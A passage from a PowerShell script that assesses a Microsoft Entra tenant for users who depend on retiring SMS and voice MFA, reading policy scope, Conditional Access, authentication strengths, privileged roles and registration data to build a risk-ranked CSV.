# way to tell a correct total from one that quietly lost people.
#
# Not a warning, because disabled accounts are the ordinary case and documented. It is a
# number to sanity-check: if it does not roughly match the disabled accounts you expect,
# something is wrong with the read rather than with the tenant.
$usersSkippedNotEnabled = $users.Count - $enabledUsers.Count

$enabledUserIndex = @{}
foreach ($user in $enabledUsers) { $enabledUserIndex[[string](Get-PropertyValue $user 'id')] = $user }

Write-Host 'Reading authentication methods policy (campaign and migration state)...' -ForegroundColor Cyan
$policyInfo = Get-AuthenticationMethodsPolicyInfo

Write-Host 'Resolving SMS and voice policy scope (nested groups and exclusions)...' -ForegroundColor Cyan
$smsScope = Get-MethodPolicyScope -Method sms -EnabledUserIndex $enabledUserIndex
$voiceScope = Get-MethodPolicyScope -Method voice -EnabledUserIndex $enabledUserIndex

# The other half of the question, and the one nothing else asks: is the destination open?
#
# Every recommendation this tool makes ends in "register a passkey or Authenticator". That
# is only actionable if the method is enabled in the policy AND the user is inside its
# scope. Microsoft states the prerequisite plainly -- before running a registration
# campaign, passkeys must be enabled and the SMS/voice population must be inside a
# passkey-enabled policy -- and a tenant that skipped it produces the worst kind of
# migration: the work queue is correct, the tickets go out, and the users cannot comply.
# Read here rather than inferred from registrations, because a user with nothing
# registered looks identical whether the method is available to them or not.
Write-Host 'Resolving passkey and Authenticator policy scope (can these users actually move?)...' -ForegroundColor Cyan
# Who holds a directory role. Read before the rows are built so each row can say whether
# it is being held back from the actionable exports, and so a failure here is known before
# anything is written rather than discovered at export time.
Write-Host 'Reading directory role assignments and PIM eligibility (who is privileged?)...' -ForegroundColor Cyan
$privilegeSet = Get-PrivilegedUserSet -EnabledUserIndex $enabledUserIndex -Now $assessmentStartUtc
if (-not $privilegeSet.Complete) {
    Write-Warning 'Privileged-account discovery did not complete. The actionable no-passkey exports will be withheld rather than published with a population that cannot be vouched for:'
    foreach ($gap in $privilegeSet.Gaps) { Write-Warning "  $gap" }
}
if (-not $privilegeSet.PimLicensed) {
    # Said where the read happens, because the same 400 used to stop the targeting lists.
    Write-Host '  This tenant is not licensed for PIM (no Entra ID P2 or Governance), so it holds no PIM-eligible roles. Discovery continues on active role assignments.' -ForegroundColor Yellow
}

$passkeyScope = Get-MethodPolicyScope -Method fido2 -EnabledUserIndex $enabledUserIndex
$authenticatorScope = Get-MethodPolicyScope -Method microsoftAuthenticator -EnabledUserIndex $enabledUserIndex

# The two tenant-wide reads that close the remaining API-readable blind spots: a custom
# authentication strength quietly permitting SMS or voice, and the question of whether any
# enabled Conditional Access policy requires MFA at all. Both use Policy.Read.All, which
# this run already holds. Each failure is survived and marked (unreadable) rather than
# thrown -- the per-user assessment is still worth having -- and marked is the word:
# an unreadable check must never render as a passed one.
Write-Host 'Reading authentication strengths and Conditional Access MFA policies...' -ForegroundColor Cyan
$authStrengthsReadable = $true
$authStrengthFindings = @()
try {
    # @() at the call site, not just inside the function: PowerShell unrolls a
    # zero-element pipeline across a function's own return boundary regardless of the
    # @() wrapped around it inside Get-AuthenticationStrengthReport. Only wrapping here
    # stops a tenant with no matching strengths from assigning $null.
    $authStrengthFindings = @(Get-AuthenticationStrengthReport)
}
catch {
    $authStrengthsReadable = $false
    Write-Warning "Authentication strengths could not be read, so that area is unassessed: $($_.Exception.Message)"
}

$caReadable = $true
# The one read of Conditional Access. Every CA-derived report below is computed from this
# collection, so $caReadable describes all of them at once.
$caPolicies = @()
$caMfaPolicies = @()
$caRegistrationPolicies = @()
try {
    # Same reason as the strengths read above: the call site's @() is what actually
    # protects against $null, not the one inside the function.
    $caPolicies = @(Get-GraphCollection -Uri "$script:GraphBase/identity/conditionalAccess/policies")
    $caMfaPolicies = @(Get-ConditionalAccessMfaReport -Policies $caPolicies)
    $caRegistrationPolicies = @(Get-RegistrationConditionalAccessReport -Policies $caPolicies)
}
catch {
    $caReadable = $false
    Write-Warning "Conditional Access policies could not be read, so MFA enforcement is unassessed: $($_.Exception.Message)"
    Write-Warning 'Reading CA needs Policy.Read.All plus a role that can see Conditional Access (Global Reader or Security Reader).'
}

# CA policies whose grant runs through a strength that permits SMS or voice. If that
# strength retires unsatisfied, these are the policies that start failing users.
$retiringStrengthIds = @($authStrengthFindings | ForEach-Object { $_.Id })
$caOnRetiringStrength = @($caMfaPolicies | Where-Object { $_.AuthStrengthId -and $_.AuthStrengthId -in $retiringStrengthIds })

# The narrower set Microsoft names: policies whose strength accepts a phone but no passkey.
# A phone-only user who registers a passkey still fails these, so they are the policies
# that keep someone blocked after doing what the campaign asked.
$phoneNotPasskeyStrengthIds = @($authStrengthFindings | Where-Object AllowsPhoneNotPasskey | ForEach-Object { $_.Id })
$caOnPhoneNotPasskeyAny = @($caOnRetiringStrength | Where-Object { $_.AuthStrengthId -in $phoneNotPasskeyStrengthIds })
# Only a strength the policy cannot be satisfied without keeps a passkey user blocked. One
# offered beside another control under "require one of" is listed apart, not counted.
$caOnPhoneNotPasskeyStrength = @($caOnPhoneNotPasskeyAny | Where-Object StrengthIsMandatory)
$caOnPhoneNotPasskeyOptional = @($caOnPhoneNotPasskeyAny | Where-Object { -not $_.StrengthIsMandatory })

# Enabled policies that block the registration page outright or under a condition. The
# count the sweep carries: above zero means some no-passkey users may never see the nudge.
$caRegistrationBlocking = @($caRegistrationPolicies |
    Where-Object { $_.Effect -in @('BlocksRegistration', 'BlocksRegistrationUnderConditions') })

Write-Host 'Reading authentication-method registration report...' -ForegroundColor Cyan
# $top is held at 500 for the reports endpoint; it rejects larger page sizes on some tenants.
$registrations = Get-GraphCollection -Uri "$script:GraphBase/reports/authenticationMethods/userRegistrationDetails?`$top=500"
$registrationIndex = @{}
foreach ($registration in $registrations) { $registrationIndex[[string](Get-PropertyValue $registration 'id')] = $registration }

# Entra stores a phone number with a type rather than "SMS" or "voice" registrations.
# mobilePhone can satisfy both SMS and voice; officePhone is voice-only; smsSignIn is
# primary SMS sign-in. All four are retired with Microsoft-provided telecom delivery.
# The older enum spellings are here too. Microsoft's usageAuthMethod enum carries both
# generations of names, and which one a tenant's report uses is not something to discover
# on the day. Listing a phone method that never appears costs nothing; missing one hides
# somebody who loses their sign-in.
$phoneMethods = @(
    'mobilePhone', 'alternateMobilePhone', 'officePhone', 'smsSignIn'
    'sms', 'mobileSMS', 'mobileCall', 'alternateMobileCall'
)

# Methods that both survive the retirement and can satisfy MFA on their own.
#
# This list is the difference between "has no passkey" and "cannot sign in". Microsoft's
# blocking prompt on 2027-02-01 applies to users whose ONLY available MFA method is SMS or
# voice. A user with Microsoft Authenticator push is not passwordless-capable and is not
# blocked either, because Authenticator is not being retired.
#
# Deliberately excluded: email and securityQuestion satisfy self-service password reset,
# not MFA. temporaryAccessPass is time-limited by design and is a remediation aid rather
# than a durable method, so counting it would mark somebody safe who is not.
$survivingMfaMethods = @(
    'microsoftAuthenticatorPush'
    'softwareOneTimePasscode'
    'hardwareOneTimePasscode'
    'fido2SecurityKey'
    'windowsHelloForBusiness'
    'passKeyDeviceBound'
    'passKeyDeviceBoundAuthenticator'
    'passKeyDeviceBoundWindowsHello'
    'macOsSecureEnclaveKey'
    'x509Certificate'
    'x509CertificateSingleFactor'
    'x509CertificateMultiFactor'

    # Both turned up on the first run against a real tenant, in the UnrecognizedMethods
    # list, where being unrecognized means being treated as not surviving. Nobody was
    # mis-banded there because every one of those users also held Authenticator push --
    # but a user whose only surviving method was a synced passkey would have been reported
    # as locked out on 2027-02-01 when they are perfectly fine. A false positive on the
    # one number this tool exists to get right.
    'passKeySynced'
    'microsoftAuthenticatorPasswordless'

    # A third-party MFA provider (Duo, Okta, RSA and the rest) surfaced through Entra's
    # External Authentication Methods. Microsoft states plainly that a sign-in completed
    # with one "is considered to meet the Microsoft Entra MFA requirement", and it is not
    # SMS or voice, so it survives the retirement untouched. Left out of this list, an
    # entire tenant that standardised on an external provider reported every phone-holding
    # user as losing their sign-in -- a false lockout on the one number this tool exists
    # to get right, and the kind that gets read aloud in a client meeting.
    #
    # Worth knowing when reading a CA policy beside this: an external method satisfies
    # "Require multifactor authentication" but does NOT satisfy an authentication strength,
    # including the built-in MFA strength. That is a conditional-access question, not a
    # retirement one, and it does not change whether the user can still sign in.
    'externalAuthMethod'

    # The older spellings of methods already in this list, from the same enum.
    'fido'
    'appNotification'
    'appCode'
)

# The passkey subset of the list above, which is a narrower question than "can this user
# still sign in" and the one an operator running the rollout actually asks: who holds a
# passkey, and who still needs one.
#
# Microsoft's own taxonomy decides the membership here, not a guess about what sounds
# passkey-shaped. "FIDO2 security keys are device-bound passkeys stored on a physical
# authenticator", so fido2SecurityKey and its older spelling fido are in. Device-bound
# passkeys (Authenticator, Windows Hello) and synced passkeys (iCloud Keychain, Google
# Password Manager) each have their own enum value, and all four are in.
#
# Deliberately NOT here, though all three are passwordless and all three survive the
# retirement:
#
#   windowsHelloForBusiness            Graph carries a separate passKeyDeviceBoundWindowsHello
#                                      value for Hello registered AS a passkey. Folding plain
#                                      Hello in would make that distinction unreportable, and
#                                      report a passkey the user has not registered.
#   microsoftAuthenticatorPasswordless Passwordless phone sign-in, which predates passkeys and
#                                      is not FIDO2. Microsoft lists it beside FIDO2 and Hello
#                                      under isPasswordlessCapable, not under passkeys.
#   macOsSecureEnclaveKey              The macOS Platform Credential. Hardware-backed and
#                                      phishing-resistant, but Microsoft does not document it
#                                      as a passkey type.
#
# Those users show blank in PasskeyMethods while still naming their method in
# AllMethodsRegistered, so "no passkey" never silently reads as "no protection". This is
# also why the column is not sourced from isPasswordlessCapable, which Microsoft defines as
# covering FIDO2, Windows Hello for Business AND Authenticator passwordless together: as a
# passkey answer it over-counts, and over-counting here marks a rollout finished when it is
# not.
$passkeyMethods = @(
    'passKeyDeviceBound'
    'passKeyDeviceBoundAuthenticator'
    'passKeyDeviceBoundWindowsHello'
    'passKeySynced'
    'fido2SecurityKey'
    'fido'
)

# Anything Microsoft adds later, or that this list has not caught up with, is treated as
# NOT surviving, so an unrecognized method makes a user look more exposed rather than less.
# Over-warning costs a review; under-warning costs somebody their Monday morning. The
# unrecognized names are surfaced in the summary so the list can be maintained.
$script:UnrecognizedMethods = [System.Collections.Generic.HashSet[string]]::new([System.StringComparer]::OrdinalIgnoreCase)

# Stands in for the dropped InRegistrationReport column. Defined once because the summary
# counts these rows and the CSV displays them, and the two must not drift apart.
$script:NoReportRowMarker = '(no row in registration report)'
# Stands in for privilege on a run whose role reads did not all succeed. A blank would read
# as "not privileged", which is the one thing such a run cannot say.
$script:PrivilegeNotDetermined = '(not determined)'
# qrCode is deliberately here and not in $survivingMfaMethods. It survives the retirement,
# but Microsoft documents it as "a single-factor method in which the PIN (something you
# know) is a credential" -- so it does not keep a phone-only frontline worker signed in,
# and counting it as surviving would mark those users safe when they are not. Listing it
# here rather than leaving it unrecognised keeps it out of UnrecognisedMethods, which
# exists to name genuinely unknown spellings rather than known-and-classified ones.
$nonMfaMethods = @('email', 'securityQuestion', 'temporaryAccessPass', 'temporaryAccessPassMultiUse', 'appPassword', 'qrCode')

# The legacy per-user MFA read, when asked for. A whole-tenant failure here is reported and
# survived rather than thrown: the rest of the assessment is still worth having, and the
# column says '(unreadable)' for everyone so nobody reads the run as having checked.
$perUserMfaStates = @{}
if (-not $SkipLegacyPerUserMfa) {
    $batches = [math]::Ceiling($enabledUsers.Count / 20)
    Write-Host "Reading legacy per-user MFA state for $($enabledUsers.Count) users ($batches batched request(s), beta endpoint)..." -ForegroundColor Cyan
    try {
        $perUserMfaStates = Get-LegacyPerUserMfaState -UserId @($enabledUserIndex.Keys)
    }
    catch {
        Write-Warning "Legacy per-user MFA could not be read, so that exposure is unassessed: $($_.Exception.Message)"
        Write-Warning 'The most common cause is missing Policy.Read.All. Every row will read (unreadable) rather than being assumed clean. Pass -SkipLegacyPerUserMfa to stop attempting it.'
    }
}

$rows = foreach ($user in $enabledUsers) {
    $id = [string](Get-PropertyValue $user 'id')
    $registration = $registrationIndex[$id]
    # Assigned in two statements deliberately. `$x = if (...) { @() }` yields $null, not an
    # empty array, because PowerShell unrolls an empty collection to nothing on the way out
    # of the expression. Every user absent from the registration report went down that
    # branch, so anything downstream that would not take $null crashed the whole run on any
    # tenant with a recently created account.
    $methods = @()
    if ($registration) { $methods = @(Get-PropertyValue $registration 'methodsRegistered') }
    $matchingMethods = @($methods | Where-Object { $_ -in $phoneMethods })

    $inSmsScope = $smsScope.UserIds.Contains($id)
    $inVoiceScope = $voiceScope.UserIds.Contains($id)
    $inPolicyScope = $inSmsScope -or $inVoiceScope
    $hasPhoneMethod = $matchingMethods.Count -gt 0
    $isPasswordlessCapable = if ($registration) { [bool](Get-PropertyValue $registration 'isPasswordlessCapable') } else { $false }
    $isAdmin = if ($registration) { [bool](Get-PropertyValue $registration 'isAdmin') } else { $false }
    $userType = [string](Get-PropertyValue $user 'userType')

    $signInAge = if ($signInActivityAvailable) {
        Get-SignInAge -SignInActivity (Get-PropertyValue $user 'signInActivity') -Now $assessmentStartUtc
    } else { $script:SignInAgeUnavailable }

    # Three states with three meanings, and they must not collapse into each other:
    # not asked for, asked for but unanswered, and a real verdict.
    $perUserMfaState = if ($SkipLegacyPerUserMfa) { $script:PerUserMfaNotChecked }
    elseif ($perUserMfaStates.ContainsKey($id)) { [string]$perUserMfaStates[$id] }
    else { $script:PerUserMfaUnreadable }

    $risk = Get-RiskAssessment -InPolicyScope $inPolicyScope -HasPhoneMethodRegistered $hasPhoneMethod `
        -IsPasswordlessCapable $isPasswordlessCapable -IsAdmin $isAdmin -UserType $userType `
        -PerUserMfaState $perUserMfaState

    $phoneMethodList = ($matchingMethods -join '; ')

    # The precise Microsoft criterion for the 2027-02-01 blocking prompt: a phone method
    # registered and nothing else that both survives the retirement and satisfies MFA.
    # This is a narrower and more actionable population than "not passwordless-capable",
    # which also sweeps up everyone holding Authenticator push.
    foreach ($method in $methods) {
        if ($method -notin $phoneMethods -and $method -notin $survivingMfaMethods -and $method -notin $nonMfaMethods) {
            [void]$script:UnrecognizedMethods.Add([string]$method)
        }
    }
    $onlyPhoneBasedMfa = Test-OnlyPhoneBasedMfa -MethodsRegistered ([string[]]$methods) `
        -PhoneMethods $phoneMethods -SurvivingMfaMethods $survivingMfaMethods

    $passkeyMethodList = Get-PasskeyMethodList -MethodsRegistered ([string[]]$methods) `
        -PasskeyMethods $passkeyMethods
    $survivingMfaMethodList = Get-SurvivingMfaMethodList -MethodsRegistered ([string[]]$methods) `
        -SurvivingMfaMethods $survivingMfaMethods

    $privilegeSource = if (-not $privilegeSet.Complete) { $script:PrivilegeNotDetermined }
    elseif ($privilegeSet.UserIds.Contains($id)) {
        if ($privilegeSet.Sources.ContainsKey($id)) { [string]$privilegeSet.Sources[$id] } else { 'Directory role' }
    }
    # Matches Get-NoPasskeyCandidate, which holds such a user back from both exports, so the
    # assessment row says why they are missing from them.
    elseif ($isAdmin) { 'Admin per registration report' }
    else { '' }

    # A different population from BlockedAtRetirement: not locked out -- a stronger method
    # is registered -- but still shown a text message by default today, with nothing
    # scheduled to change that before it stops working. The summary aggregates this from
    # the finished rows below, the same way every other tenant-wide count in this script does.
    $rawPreferred = [string](Get-PreferredAuthenticationMethod -Registration $registration)
    $preferredMethod = Get-FriendlyMethodName $rawPreferred

    # The same tracking the registered methods get, and for the same reason. A live tenant
    # returned two spellings this script had never heard of, and because an unknown value
    # passes through Get-FriendlyMethodName untranslated, the only symptom was a raw enum
    # name sitting in a column of plain English -- easy to miss, and silently wrong in the
    # count if the value happened to be an SMS one. An unrecognized value now names itself
    # in the summary rather than waiting to be noticed.
    if ($rawPreferred -and $rawPreferred -ne $script:NoReportRowMarker -and
        $rawPreferred -notin $script:PreferredMethodValues) {
        [void]$script:UnrecognizedMethods.Add($rawPreferred)
    }

    $upn = [string](Get-PropertyValue $user 'userPrincipalName')

    # Excluded users keep their row so the export stays a complete record of what was
    # assessed -- a filter that silently removes people from a security assessment is how
    # a real account disappears behind a sloppy pattern. They are marked rather than
    # dropped, which also means every downstream filter on the actionable bands excludes
    # them without needing to know the parameter exists.
    $isExcluded = Test-UpnExcluded -UserPrincipalName $upn -Pattern $ExcludeUpnPattern

    $rowRisk = if ($isExcluded) { 'Excluded' } else { $risk[0] }

    # External users whose only MFA method is a phone are their own group: BlockedAtRetirement
    # stays True on the row (a phone IS their only method), ExternalUser tells them apart,
    # and the summary counts them as ExternalPhoneOnly instead of BlockedAtRetirement. The
    # instruction differs because a passkey cannot be registered for them in this tenant
    # yet (see Get-RetirementWording), so "register a passkey" would send a technician to
    # a dead end.
    $isExternal = Test-ExternalUser -User $user
    $externalPhoneOnly = $onlyPhoneBasedMfa -and $isExternal -and -not $isExcluded

    $rowReason = if ($isExcluded) {
        'Matched -ExcludeUpnPattern, so not assessed as a migration candidate.'
    }
    elseif ($externalPhoneOnly) { "$($risk[1]) External user: a passkey cannot be registered for them in this tenant yet." }
    else { $risk[1] }

    $nextStep = if ($isExcluded) {
        'No action. Excluded by pattern at run time. Confirm this is a non-human account before treating the exclusion as correct.'
    }
    elseif ($externalPhoneOnly) { (Get-RetirementWording -Now $assessmentStartUtc).ExternalNextStep }
    # A privileged external user who holds a surviving method is not stopped, but the
    # Critical instruction is a FIDO2 key or passkey, which they cannot register here.
    elseif ($isExternal -and $rowRisk -eq 'Critical') { (Get-RetirementWording -Now $assessmentStartUtc).ExternalPrivilegedNextStep }
    # The High instruction is the passkey campaign, whose lists leave external users out.
    elseif ($isExternal -and $rowRisk -eq 'High') { (Get-RetirementWording -Now $assessmentStartUtc).ExternalOtherNextStep }
    else {
        Get-RemediationStep -Risk $risk[0] -HasPhoneMethodRegistered $hasPhoneMethod `
            -UserType $userType -PhoneMethodsRegistered $phoneMethodList `
            -PerUserMfaState $perUserMfaState -ExternalUser:$isExternal -Now $assessmentStartUtc
    }

    # A user with no row in the registration report is not the same as a user with nothing
    # registered, and the difference matters: the first is missing data, the second is a
    # finding. Rather than carry a separate InRegistrationReport column for it, the absence
    # is stated in the column somebody actually reads.
    $allMethods = if ($registration) { ($methods -join '; ') } else { $script:NoReportRowMarker }

    # Twenty-one columns, chosen so the file is readable in Excel. The registration report
    # also returns isMfaCapable, isMfaRegistered, and a per-row timestamp; none of them
    # changed what anybody did with the file, and the evidence age is still reported once,
    # as OldestReportRowUtc in the summary. PreferredMethod is the one addition to that
    # list: what the sign-in prompt actually defaults to, a different question from what
    # is merely registered, and the field a real tenant showed users still defaulting to
    # SMS on even after registering something stronger.
    #
    # PerUserMfaState is always written, even on a run that did not ask for it. A column
    # that appears and disappears between runs breaks Compare-EntraSmsVoiceAssessment and
    # every spreadsheet built on the file; a column that says '(not checked)' does not.
    [PSCustomObject][ordered]@{
        Risk                  = $rowRisk
        Reason                = $rowReason
        NextStep              = $nextStep
        BlockedAtRetirement   = ($onlyPhoneBasedMfa -and -not $isExcluded)
        # The date Microsoft's blocking prompt applies to this user: 2027-07-01 for an
        # active Global Administrator or an external user, 2027-02-01 for everyone else.
        # On every row, not only the blocked ones, so a sort by date is a work order.
        RetirementDate        = Get-UserRetirementDate -IsExternal $isExternal `
            -IsActiveGlobalAdmin $privilegeSet.GlobalAdminUserIds.Contains($id) `
            -GlobalAdminComplete $privilegeSet.GlobalAdminComplete
        # Credentials homed outside this tenant (Test-ExternalUser), not userType: a B2B
        # member is external and an internal guest is not. With BlockedAtRetirement, the
        # pair that marks the separate external group in the file itself, so a filter on
        # the CSV finds the same people the summary's ExternalPhoneOnly counts.
        ExternalUser          = $isExternal
        DisplayName           = [string](Get-PropertyValue $user 'displayName')
        UserPrincipalName     = $upn
        UserType              = $userType
        IsAdmin               = $isAdmin
        InSmsPolicyScope      = $inSmsScope
        InVoicePolicyScope    = $inVoiceScope
        PerUserMfaState       = $perUserMfaState
        DaysSinceLastSignIn   = $signInAge
        PhoneMethodsRegistered = $phoneMethodList
        AllMethodsRegistered  = $allMethods
        # The subset of the full list that keeps working and satisfies MFA alone: "who has
        # MFA beyond SMS and voice". Blank means none; on a row whose AllMethodsRegistered
        # reads '(no row in registration report)' blank means unknown, as for PasskeyMethods.
        SurvivingMfaMethods   = $survivingMfaMethodList
        # Beside the full list rather than next to the risk bands, because the question it
        # answers is "what does this person hold", not "how exposed are they". Blank means
        # no passkey; a blank on a row whose AllMethodsRegistered says
        # '(no row in registration report)' means unknown, not none, which is why the
        # marker is left to that column to state rather than repeated here.
        PasskeyMethods        = $passkeyMethodList
        # Why this user is, or is not, held out of the actionable exports. Blank means no
        # directory role was found; text names where the role came from. On a run whose
        # privilege discovery failed every row reads '(not determined)' instead of blank,
        # because a blank would assert something this run could not establish -- and that
        # assertion is exactly what would sweep an administrator into a bulk campaign.
        #
        # One column rather than a boolean plus a reason: the same convention
        # PhoneMethodsRegistered and PasskeyMethods already use, and it keeps the file a
        # width somebody can still read in Excel.
        PrivilegeSource       = $privilegeSource
        PreferredMethod       = $preferredMethod
        IsPasswordlessCapable = $isPasswordlessCapable
        UserId                = $id
    }
}

$rows = @($rows)
# PhoneMethodsRegistered rather than the HasPhoneMethodRegistered column that used to
# exist: trimming the schema left this reading a property the rows no longer carry, which
# under StrictMode throws. It survived review because `-or` short-circuits, so the bad
# access is only reached for a user outside both policy scopes -- which is every Moderate
# and Informational user, and therefore every real tenant.
#
# `Risk -eq 'Excluded'` is in the filter for a different reason: the README and the console
# both promise that an excluded user stays in the file marked Excluded, so the operator can
# audit what the pattern removed. Without this clause an excluded user who is outside both
# scopes and holds no phone method is dropped from the default export entirely, and a
# pattern that quietly matched a real person leaves no trace anywhere.
#
# Legacy per-user MFA is in the filter for a third reason: it is a scope the two boolean
# columns do not represent. A user enforced there with no phone method registered yet is
# High and belongs in the file, but matches none of the other terms.
$affectedRows = @($rows | Where-Object {
    $_.InSmsPolicyScope -or $_.InVoicePolicyScope -or $_.PhoneMethodsRegistered -or
    $_.Risk -eq 'Excluded' -or $_.PerUserMfaState -in @('enabled', 'enforced')
})

# Excluded rows stay in the export as a record of what the pattern removed, and are kept
# out of every number. Counting them as candidates would defeat the point of excluding
# them; dropping them from the file would hide a mistake in the pattern.
$candidateRows = @($affectedRows | Where-Object Risk -ne 'Excluded')
$exportRows = if ($IncludeUnaffected) { $rows } else { $affectedRows }

# Sort so remediation order is the read order: highest risk first, admins ahead of standard users.
$riskOrder = @{ Critical = 0; High = 1; Moderate = 2; Low = 3; Informational = 4; Excluded = 5 }
$exportRows = @($exportRows | Sort-Object `
    @{ Expression = { $riskOrder[$_.Risk] }; Ascending = $true }, `
    @{ Expression = 'IsAdmin'; Descending = $true }, `
    @{ Expression = 'DisplayName'; Ascending = $true })

$outputDirectory = Split-Path -Parent $OutputPath
if ($outputDirectory) { New-ProtectedDirectory -Path $outputDirectory -SkipAclHardening:$SkipAclHardening }

# The two targeting exports, named here so a copy left by an earlier run is removed BEFORE
# this run writes anything. Removing them only at the end, and only when this run withheld
# them, left two gaps: a run that stopped part-way kept yesterday's lists beside today's
# assessment, and a file that could not be deleted (open in Excel) was reported as removed
# while it stayed exactly where today's list would go. Now either the old lists are gone
# before the first write, or the run stops here having written nothing.
$campaignListPath = [System.IO.Path]::ChangeExtension($OutputPath, $null).TrimEnd('.') + '_SmsVoiceUsers_NoPasskey.csv'
$noPasskeyListPath = [System.IO.Path]::ChangeExtension($OutputPath, $null).TrimEnd('.') + '_NoPasskey_Nonprivileged.csv'
$groupImportPath = [System.IO.Path]::ChangeExtension($OutputPath, $null).TrimEnd('.') + '_CampaignGroup_Import.csv'
$removedStaleExports = [System.Collections.Generic.List[string]]::new()
foreach ($stale in @($noPasskeyListPath, $campaignListPath, $groupImportPath)) {
    if (-not (Test-Path -LiteralPath $stale)) { continue }
    $removeError = ''
    try { Remove-Item -LiteralPath $stale -Force -ErrorAction Stop }
    catch { $removeError = $_.Exception.Message }
    if (Test-Path -LiteralPath $stale) {
        throw "Could not remove $stale, a targeting list from an earlier run, so this run has stopped before writing anything. Close the file if it is open (Excel locks it) and run again. $removeError"
    }
    $removedStaleExports.Add([System.IO.Path]::GetFileName($stale))
}

if ($exportRows.Count -eq 0) {
    Write-Warning 'No migration candidates were found. A header-only CSV will be written for evidence retention.'
}
Export-AssessmentCsv -Data $exportRows -Path $OutputPath -HeaderWhenEmpty $script:AssessmentColumns -SkipAclHardening:$SkipAclHardening

# The registration report lags live directory state; the oldest row age is the honest
# confidence marker for the whole assessment, so it is surfaced in the summary.
#
# Read from the raw Graph payloads rather than the assessment rows: the per-row timestamp
# is no longer written to the CSV, and the rows carry only what the CSV needs.
$reportTimestamps = @($registrations |
    ForEach-Object { Get-PropertyValue $_ 'lastUpdatedDateTime' } |
    Where-Object { $_ })

# Include and exclude targets neither scope resolution could turn into users.
$unresolvedTargets = @($smsScope.UnresolvedTargets) + @($voiceScope.UnresolvedTargets) +
    @($passkeyScope.UnresolvedTargets) + @($authenticatorScope.UnresolvedTargets)

# Users the retirement strands who have no enabled method to move to. Counted from the
# rows rather than the policy alone, because "passkeys are enabled" and "passkeys are
# enabled for the people who need them" are different statements and only the second one
# ends the migration. A blocked user outside both scopes cannot act on any instruction
# this tool gives them, so this number gates the campaign rather than following it.
#
# External users are left out: these counts are parts of BlockedAtRetirement, which no
# longer includes them, and a passkey policy scope is no destination for a user who cannot
# register a passkey in this tenant anyway.
$blockedRows = @($rows | Where-Object { $_.BlockedAtRetirement -and -not $_.ExternalUser })
$blockedOutsidePasskey = @($blockedRows | Where-Object { -not $passkeyScope.UserIds.Contains([string]$_.UserId) })
$blockedOutsideAuthenticator = @($blockedRows | Where-Object { -not $authenticatorScope.UserIds.Contains([string]$_.UserId) })
$blockedWithNoDestination = @($blockedRows | Where-Object {
        -not $passkeyScope.UserIds.Contains([string]$_.UserId) -and
        -not $authenticatorScope.UserIds.Contains([string]$_.UserId)
    })

# PreferredMethod reaches the rows already translated for a reader, so the tenant-wide
# count below has to match on display names. Deriving them from the enum through the same
# two functions the rows went through means a change to either -- a new Graph value, a
# reworded label -- cannot leave the count matching on a string nothing produces any more.
$phonePreferredLabels = @($script:PreferredMethodValues |
    Where-Object { Test-PreferredMethodIsPhone -Raw $_ } |
    ForEach-Object { Get-FriendlyMethodName $_ })

$mfaCoverage = Get-MfaCoverage -Rows $rows

$summary = [PSCustomObject][ordered]@{
    TenantId                   = $graphContext.TenantId
    AssessmentTimeUtc          = $assessmentStartUtc.ToString('o')
    DirectoryUsersReturned     = $users.Count
    EnabledUsersAssessed       = $enabledUsers.Count
    UsersSkippedNotEnabled     = $usersSkippedNotEnabled
    RegistrationCampaignState  = $policyInfo.RegistrationCampaignState
    # Anything short of migrationComplete means the legacy per-user MFA service settings
    # page and the legacy SSPR authentication-methods page still govern this tenant, and
    # neither has an API. The console spells out the manual checks when that is the case.
    PolicyMigrationState       = $policyInfo.PolicyMigrationState
    SmsPolicyState             = $smsScope.State
    VoicePolicyState           = $voiceScope.State
    SmsPolicyInclude           = ($smsScope.IncludeNotes -join ' | ')
    SmsPolicyExclude           = ($smsScope.ExcludeNotes -join ' | ')
    VoicePolicyInclude         = ($voiceScope.IncludeNotes -join ' | ')
    VoicePolicyExclude         = ($voiceScope.ExcludeNotes -join ' | ')
    InSmsPolicyScope           = @($rows | Where-Object InSmsPolicyScope).Count
    InVoicePolicyScope         = @($rows | Where-Object InVoicePolicyScope).Count
    # Sits next to the two counts above because it qualifies them. Above zero means those
    # counts are a floor, not a total: the policy targets somebody this run could not
    # resolve to users, so the tenant is at least as exposed as reported, possibly more.
    UnresolvedPolicyTargets    = (@($unresolvedTargets) -join ' | ')
    # SMS as the first factor, not just as MFA: targets on the SMS policy flagged usable
    # for sign-in. Those users' sign-in itself runs on the retiring method.
    SmsSignInEnabledFor        = (@($smsScope.SignInEnabledTargets) -join ' | ')
    # Authentication strengths whose allowed combinations include SMS or voice, and the
    # subset with nothing else left. Unreadable is stated, never blanked into looking clean.
    AuthStrengthsAllowingSmsVoice = if (-not $authStrengthsReadable) { '(unreadable)' } else {
        (@($authStrengthFindings | ForEach-Object { "$($_.DisplayName) [$($_.PolicyType)] combos: $($_.RetiringCombinations)" }) -join ' | ')
    }
    AuthStrengthsOnlySmsVoice  = if (-not $authStrengthsReadable) { '(unreadable)' } else {
        (@($authStrengthFindings | Where-Object OnlyRetiringCombinations | ForEach-Object { $_.DisplayName }) -join ' | ')
    }
    # Whether anything enforces MFA for the users legacy per-user MFA does not cover.
    # A policy inventory by name and state -- not a per-user applicability calculation.
    CaPoliciesRequiringMfa     = if (-not $caReadable) { '(unreadable)' } else {
        (@($caMfaPolicies | ForEach-Object { "$($_.DisplayName) [$($_.State)]" }) -join ' | ')
    }
    CaMfaPoliciesEnabled       = if (-not $caReadable) { $null } else {
        @($caMfaPolicies | Where-Object State -eq 'enabled').Count
    }
    # State on every entry. Without it a disabled or report-only policy on a retiring-only
    # strength read as a live lockout path -- the same mistake the green MFA line below was
    # already fixed for, one line up from it.
    CaPoliciesOnSmsVoiceStrength = if (-not $caReadable) { '(unreadable)' } else {
        # A strength offered beside another control under "require one of" carries that control
        # in the entry: the policy does not start failing anyone who can meet it instead.
        (@($caOnRetiringStrength | ForEach-Object {
                    "$($_.DisplayName) [$($_.State)] via strength '$($_.AuthStrengthName)'$(if (-not $_.StrengthIsMandatory -and $_.GrantAlternatives) { " or $($_.GrantAlternatives)" })"
                }) -join ' | ')
    }
    # Strengths that accept a phone but no passkey, and the CA policies requiring them.
    # Needs both reads: either one missing makes the answer unknown, not empty.
    AuthStrengthsPhoneNotPasskey = if (-not $authStrengthsReadable) { '(unreadable)' } else {
        (@($authStrengthFindings | Where-Object AllowsPhoneNotPasskey | ForEach-Object { $_.DisplayName }) -join ' | ')
    }
    CaPhoneNotPasskeyStrengthEnabled = if (-not ($caReadable -and $authStrengthsReadable)) { $null } else {
